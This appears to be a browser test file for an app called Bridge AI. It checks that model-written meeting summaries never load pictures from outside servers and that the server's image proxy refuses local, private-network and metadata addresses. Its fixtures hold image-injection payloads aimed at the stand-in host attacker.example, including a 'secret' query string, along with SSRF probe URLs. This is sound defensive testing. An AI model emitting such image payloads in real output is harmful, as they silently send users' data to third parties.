// Pictures from the web, and who hears of them, in the browser named by BRIDGE_TEST_BROWSER.
//   What a model or a meeting wrote (a summary, its action items, an answer about a meeting) asks no
//   other server for a picture, however it's written: ![…](…), by reference, as HTML (a picture's
//   srcset, a video's poster, an SVG's, a table's background). Each one's words are there instead, a
//   link to it. One that's all in the text (data:) still shows. On a phone too, and nothing spills.
//   The page's own policy says the same of every view: an <img> a view forgot about is stopped.
//   A file you open still shows its pictures from the web (a README in Files, a Markdown document and
//   deck in Studio), fetched by Bridge AI, never by the page, and saved as they were; one that can't be
//   had is its words and a link. Never fetched from this computer or your network, and only a picture.
//   A deck a model wrote has none put in it. The page never reaches the web here: attacker.example
//   and pictures.example are only ever names (routes that note who asks, and a stand-in for the web).
import fs from 'node:fs'
import http from 'node:http'
import path from 'node:path'
import { startKit, startModel, checks, until, sleep, browser, page, shot, listening, noServiceWorker, spills } from '../lib/harness.mjs'
import { chartPng } from '../lib/wordfile.mjs'
import { picture } from '../../server/webpics.js'
import { withoutPictures, deckAnswer } from '../../server/studio.js'

const { ok, done } = checks('web-pictures')
const PNG = chartPng(120, 70)
// The web, as Bridge AI's server reaches it (BRIDGE_PICTURES_URL): what it was asked for.
const fetched = []
const web = http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x').searchParams.get('u') || req.url
  fetched.push(u)
  if (/gone/.test(u)) { res.writeHead(404); return res.end() }
  if (/page/.test(u)) { res.writeHead(200, { 'content-type': 'text/html' }); return res.end('<h1>Hi</h1>') }
  if (/away/.test(u)) { res.writeHead(302, { location: 'http://127.0.0.1:9/x.png' }); return res.end() }
  res.writeHead(200, { 'content-type': 'image/png' }); res.end(PNG)
})
await new Promise((r) => web.listen(0, '127.0.0.1', r))
const webUrl = `http://127.0.0.1:${web.address().port}`
const kit = await startKit('web-pictures', { config: { name: 'Sam Tester' }, env: { BRIDGE_PICTURES_URL: webUrl } })
const model = await startModel('web-pictures')
const { b, which } = await browser()
const tag = which === 'webkit' ? 'webkit-' : ''
const api = kit.api
const pages = []
// Every request the page makes to anywhere but Bridge AI, answered here (never the web).
const asked = []
const open = async (look = {}) => {
  const pg = await page(b, kit.url, { ...look, before: async (ctx) => {
    await noServiceWorker(ctx)
    await ctx.route((u) => !['127.0.0.1', 'localhost'].includes(u.hostname) && /^https?:$/.test(u.protocol), (r) => { asked.push(r.request().url()); return r.fulfill({ contentType: 'image/png', body: PNG }) })
  } })
  pages.push(pg)
  return pg
}
const part = async (name, fn) => { try { await fn() } catch (e) { ok(false, `${name}: crashed: ${e.stack}`) } }
const E = 'https://attacker.example'
const DATA = `data:image/png;base64,${PNG.toString('base64')}`
const EVIL = [
  `![Quarterly chart](${E}/inline.png?d=secret)`, '![By reference][r]', '![short]',
  `<img src="${E}/html.png" alt="As HTML">`, `<img srcset="${E}/set.png 2x" alt="A set">`, `<img src="//attacker.example/bare.png">`,
  `<picture><source srcset="${E}/source.png"><img src="${E}/inner.png" alt="In a picture"></picture>`,
  `<video poster="${E}/poster.png" src="${E}/clip.mp4"></video>`, `<audio src="${E}/sound.mp3" autoplay></audio>`,
  `<svg width="40" height="40"><title>A drawing</title><image href="${E}/svg.png" width="40" height="40"/></svg>`,
  `<table background="${E}/table.png"><tr><td background="${E}/cell.png">A cell</td></tr></table>`,
  `<p style="background:url(${E}/style.png)">Styled</p>`, `<input type="image" src="${E}/input.png">`,
  `[![In a link](${E}/linked.png)](https://example.com/report)`, `![All here](${DATA})`, `![A path](/api/config)`,
].join('\n\n')
const REFS = `\n\n[r]: ${E}/ref.png\n[short]: ${E}/short.png\n`

try {
  await api('/setup', { name: 'Sam Tester' })
  await api('/providers/openai', { values: { OPENAI_API_KEY: 'sk-test', OPENAI_BASE_URL: `${model.url}/v1` } }, 'PUT')
  await api('/settings', { meetings: { autoSummary: false, cleanup: false, nameSpeakers: false } }, 'PATCH')
  const meeting = async (title, summary) => {
    const M = await api('/meetings', { title, call: false })
    await api(`/meetings/${M.id}/stop`, {})
    const dir = path.join(kit.data, 'meetings', M.id)
    fs.appendFileSync(path.join(dir, 'transcript.jsonl'), `${JSON.stringify({ src: 'you', t0: 2, t1: 5, text: 'Twelve dollars a seat works for the Pro plan.', engine: 'test' })}\n`)
    fs.writeFileSync(path.join(dir, 'summary.md'), summary)
    return M.id
  }
  const plain = await meeting('Pricing review', `## Summary\n\nTwelve dollars a seat.\n\n${EVIL}${REFS}`)
  const items = await meeting('Launch review', `## Summary\n\nThe beta ships in November.\n\n![Launch chart](${E}/head.png)\n\n## Action items\n- [ ] You: send the budget ![Budget](${E}/item.png)\n\n## Open questions\n- Who signs it off? ![Later](${E}/tail.png)\n`)
  const openMeeting = async (p, id) => {
    await listening(p, 'bridge-open-meeting')
    await p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-meeting', { detail: { id: x } })), id)
    await p.waitForSelector('.mt-view .mt-title', { timeout: 15000 })
    if (!(await p.locator('.mt-summary').first().isVisible().catch(() => false))) await p.locator('.seg [data-view="summary"]').click()
    await p.locator('.mt-summary').first().waitFor({ timeout: 10000 })
  }

  // ---------- What a meeting or a model wrote ----------
  const w = await open()
  const p = w.p
  await part('a summary', async () => {
    await openMeeting(p, plain)
    await sleep(800)
    ok(!asked.length, 'a meeting\'s summary asks no other server for a picture, however it names one', asked)
    const s = p.locator('.mt-summary').first()
    const links = await s.locator('a').evaluateAll((els) => els.map((a) => [a.textContent, a.getAttribute('href'), a.target]))
    const link = (words) => links.find((l) => l[0] === words)
    ok([['Quarterly chart', '/inline.png?d=secret'], ['By reference', '/ref.png'], ['short', '/short.png'], ['As HTML', '/html.png'], ['A set', '/set.png'], ['bare.png', '/bare.png'], ['In a picture', '/inner.png']].every(([a, u]) => link(a)?.[1] === `${E}${u}` && link(a)[2] === '_blank'), 'each one\'s words are there, a link to it that opens in the browser', links)
    ok(link('In a link')?.[1] === 'https://example.com/report' && /A drawing/.test(await s.innerText()) && /A cell/.test(await s.innerText()) && /A path/.test(await s.innerText()) && !link('A path'), 'one in a link keeps that link; a drawing and one that isn\'t on the web are their words', links)
    const pics = await s.locator('img').evaluateAll((els) => els.map((i) => [i.getAttribute('src')?.slice(0, 15), i.naturalWidth]))
    ok(pics.length === 1 && pics[0][0] === 'data:image/png;' && pics[0][1] === 120, 'a picture that\'s all in the text still shows', pics)
    ok(!(await s.locator('svg, video, audio, picture, source, [srcset], [poster], [background]').count()), 'and nothing else that loads one is left')
    await shot(p, `${tag}web-pictures-summary`)
  })
  await part('action items', async () => {
    await openMeeting(p, items)
    await until(async () => (await p.locator('.mt-item-text').count()) > 0, 10000)
    await sleep(500)
    const words = await p.locator('.mt-view .md-left-out').allInnerTexts()
    ok(!asked.length && ['Launch chart', 'Budget', 'Later'].every((x) => words.includes(x)), 'nor do its action items and what\'s round them', { asked, words })
  })
  await part('an answer', async () => {
    await p.route('**/api/meetings/*/ask', (r) => r.fulfill({ json: { answer: `Here: ![Answer chart](${E}/answer.png)`, a: `Here: ![Answer chart](${E}/answer.png)`, sources: [] } }))
    const box = p.locator('.mt-view .mt-ask input, .mt-view .mt-ask textarea').first()
    if (!(await box.isVisible().catch(() => false))) await p.locator('.mt-view button', { hasText: /^\s*Ask/ }).first().click()
    await box.fill('What was decided?')
    await box.press('Enter')
    ok(!!(await until(async () => (await p.locator('.mt-a .md-left-out', { hasText: 'Answer chart' }).count()) === 1, 10000)) && !asked.length, 'nor does an answer about a meeting', { asked, answer: await p.locator('.mt-a').innerHTML().catch(() => null) })
  })
  await part('a view that forgot', async () => {
    const r = await fetch(`${kit.url}/`)
    const csp = r.headers.get('content-security-policy') || ''
    ok(/(^|; )img-src 'self' data: blob: https:\/\/s\.yimg\.com(;|$)/.test(csp), 'the page may show pictures from Bridge AI and beside Yahoo Finance\'s headlines, and nowhere else', csp)
    ok(r.headers.get('x-dns-prefetch-control') === 'off', 'and looks up no link\'s server before it\'s followed')
    const stopped = await p.evaluate((src) => new Promise((ok2) => {
      document.addEventListener('securitypolicyviolation', (e) => ok2(`${e.effectiveDirective} ${e.blockedURI}`), { once: true })
      const i = new Image(); i.src = src; document.body.append(i)
      setTimeout(() => ok2(null), 3000)
    }), `${E}/forgot.png`)
    ok(/^img-src https:\/\/attacker\.example/.test(stopped || '') && !asked.length, 'so a picture put in the page as it is, is stopped', { stopped, asked })
  })
  for (const width of [390, 320]) await part(`a phone, ${width}`, async () => {
    const ph = await open({ phone: true, mode: 'dark' })
    await ph.p.setViewportSize({ width, height: 844 })
    await openMeeting(ph.p, plain)
    await sleep(500)
    const over = await ph.p.locator('.mt-summary').first().evaluate((e) => e.scrollWidth - e.clientWidth)
    ok(!asked.length && over <= 1 && (await ph.p.locator('.mt-summary a.md-left-out').count()) >= 7, `the same on a phone (${width} px, dark), and nothing off its side`, { asked, over })
    await ph.p.locator('.mt-summary .md-left-out').first().scrollIntoViewIfNeeded()
    await shot(ph.p, `${tag}web-pictures-phone-${width}`)
    ok(!ph.errors.length, 'no page errors', ph.errors)
  })

  // ---------- A file you open ----------
  const G = 'https://pictures.example'
  const dir = path.join(kit.home, 'Work')
  fs.mkdirSync(path.join(dir, 'images'), { recursive: true })
  fs.writeFileSync(path.join(dir, 'images', 'mine.png'), PNG)
  fs.writeFileSync(path.join(dir, 'README.md'), `# Tidepool\n\n![Build](${G}/badge.png)\n\n![Mine](images/mine.png)\n\n![Lost chart](${G}/gone.png)\n\n<picture><source media="(prefers-color-scheme: dark)" srcset="${G}/dark.png"><img src="${G}/light.png" alt="Logo"></picture>\n`)
  const DOC = `# Notes\n\n![Seaside](${G}/doc.png)\n\nThe end.\n`
  fs.writeFileSync(path.join(dir, 'notes.md'), DOC)
  fs.writeFileSync(path.join(dir, 'deck.md'), `---\nmarp: true\n---\n\n![bg](${G}/bg.png?a=1&b=2)\n\n# Hello\n\n---\n\n# Two\n\n![w:200](${G}/slide.png)\n\n---\n\n<!-- _backgroundImage: "url('${G}/directive.png')" -->\n\n# Three\n`)
  const place = (await api('/places', { path: dir })).place
  const root = `place:${place.id}`
  const f = await open({ width: 1440 })
  const q = f.p
  const got = (n) => fetched.includes(`${G}/${n}`)
  await part('Files', async () => {
    await q.locator('.rail-nav-btn', { hasText: 'Studio' }).click({ timeout: 15000 })
    await q.locator('.fx-side-row[data-label="Home"]').click({ timeout: 15000 })
    await q.locator('.fx-row[data-name="Work"]').dblclick({ timeout: 15000 })
    await q.locator('.fx-row[data-name="README.md"]').click({ timeout: 15000 })
    await q.keyboard.press('Space')
    const v = q.locator('.fx-ql .md-view')
    await v.waitFor({ timeout: 10000 })
    const shown = await until(async () => { const x = await v.locator('img').evaluateAll((els) => els.map((i) => [i.alt, i.naturalWidth, (i.getAttribute('src') || '').slice(0, 5)])); return x.length === 3 && x.every((i) => i[1] === 120) ? x : null }, 12000)
    ok(!!shown && got('badge.png') && got('light.png') && !got('dark.png') && !asked.length, 'a README in Files shows its pictures from the web, fetched by Bridge AI and not the page, the light one of a light and dark pair', { shown, fetched, asked })
    ok(await v.locator('a.md-left-out', { hasText: 'Lost chart' }).getAttribute('href').catch(() => null) === `${G}/gone.png`, 'one that can\'t be had is its words and a link')
    await shot(q, `${tag}web-pictures-readme`)
    await q.keyboard.press('Escape')
  })
  const openStudio = async (name, sel) => { await listening(q, 'bridge-open-studio'); return until(async () => { await q.evaluate(({ root, name }) => window.dispatchEvent(new CustomEvent('bridge-open-studio', { detail: { root, path: name } })), { root, name }); return q.locator(sel).first().waitFor({ timeout: 3000 }).then(() => true, () => false) }, 30000, 200) }
  await part('a document', async () => {
    await openStudio('notes.md', '.sd-page .ProseMirror img')
    const doc = q.locator('.sd-page .ProseMirror')
    ok(!!(await until(async () => (await doc.locator('img').evaluate((i) => i.naturalWidth)) === 120, 10000)) && got('doc.png') && !asked.length, 'a Markdown document in Studio shows its picture', { fetched, asked })
    await doc.locator('p', { hasText: 'The end.' }).click()
    await q.keyboard.press('End')
    await q.keyboard.type(' Really.')
    await q.keyboard.press(`${process.platform === 'darwin' ? 'Meta' : 'Control'}+s`)
    const saved = await until(() => { const s = fs.readFileSync(path.join(dir, 'notes.md'), 'utf8'); return /Really/.test(s) ? s : null }, 10000)
    ok(saved?.trim() === DOC.replace('The end.', 'The end. Really.').trim(), 'and it\'s saved with the address it had', saved)
  })
  await part('a deck', async () => {
    await openStudio('deck.md', '.sd-canvas section[id]')
    const drawn = await until(async () => { const x = await q.locator('.sd-canvas').evaluate((c) => c.innerHTML); return /background-image:url\((&quot;|")blob:/.test(x) ? x : null }, 12000)
    const slides = await until(async () => { const x = await q.locator('.sd-strip').evaluate((c) => c.innerHTML); return (x.match(/blob:/g) || []).length >= 3 && x }, 12000)
    ok(!!drawn && !!slides && got('bg.png?a=1&b=2') && got('slide.png') && got('directive.png') && !asked.length, 'a deck shows its own: one behind a slide, one on it, one its directive names', { drawn: !!drawn, slides: !!slides, fetched, asked })
    await shot(q, `${tag}web-pictures-deck`)
  })
  ok(!w.errors.length && !f.errors.length, 'no page errors', [...w.errors, ...f.errors])

  // ---------- The server ----------
  await part('what it fetches', async () => {
    const no = (u, o = { standIn: null }) => picture(u, o).then(() => null, (e) => e)
    const n = fetched.length
    const near = await Promise.all([`${webUrl}/a.png`, 'http://localhost:9/a.png', 'http://[::1]/a.png', 'http://192.168.1.1/a.png', 'http://169.254.169.254/latest'].map((u) => no(u)))
    ok(near.every((e) => e && e.status >= 400) && fetched.length === n, 'never one on this computer or your network', near.map((e) => e?.message))
    const odd = await Promise.all(['file:///etc/hosts', 'javascript:1', 'https://me:pw@pictures.example/a.png', '', null].map((u) => no(u)))
    ok(odd.every((e) => e?.status === 400), 'nor from anything but a web address', odd.map((e) => e?.message))
    const at = (u, body = { url: u }) => fetch(`${kit.url}/api/web-pictures`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })
    const html = await at(`${G}/page`)
    const pic = await at(`${G}/one.png`)
    const by = await fetch(`${kit.url}/api/web-pictures?url=${encodeURIComponent(`${G}/two.png`)}`)
    ok(html.status === 502 && pic.status === 200 && pic.headers.get('content-type') === 'image/png' && /sandbox/.test(pic.headers.get('content-security-policy')) && by.status === 404 && !got('two.png'), 'only a picture is handed back, and no address in a text can ask for one', [html.status, pic.status, by.status])
  })
  await part('a deck a model wrote', async () => {
    const had = '# One\n\n![Team](images/team.png)\n\n![Logo](https://pictures.example/logo.png)'
    const made = deckAnswer(`# One\n\n![Team](images/team.png)\n\n![Logo](https://pictures.example/logo.png)\n\n![bg](${E}/bg.png)\n\n---\n\n<!-- _backgroundImage: "url('${E}/d.png')" -->\n<style>section{background:url(${E}/s.png)}</style>\n# Two ![x][y]\n\n[y]: ${E}/y.png`, had).slides.join('\n')
    ok(/!\[Team\]\(images\/team\.png\)/.test(made) && /!\[Logo\]\(https:\/\/pictures/.test(made) && !/!\[(bg|x)\]/.test(made) && /\[bg\]\(https:\/\/attacker/.test(made) && !/url\(/.test(made) && !/<style/.test(made), 'keeps the pictures the deck had, and any other is its words', made)
    const t0 = Date.now()
    withoutPictures('!['.repeat(100_000)); withoutPictures('<style>'.repeat(20_000)); withoutPictures('url(//'.repeat(50_000))
    ok(Date.now() - t0 < 2000, 'an answer made to trip it is read in moments', Date.now() - t0)
  })
} catch (e) { ok(false, `crashed: ${e.stack}`) } finally {
  for (const x of pages) await x.ctx.close().catch(() => {})
  await b.close().catch(() => {})
  model.stop?.()
  kit.stop()
  web.close()
}
process.exit(done().fail ? 1 : 0)
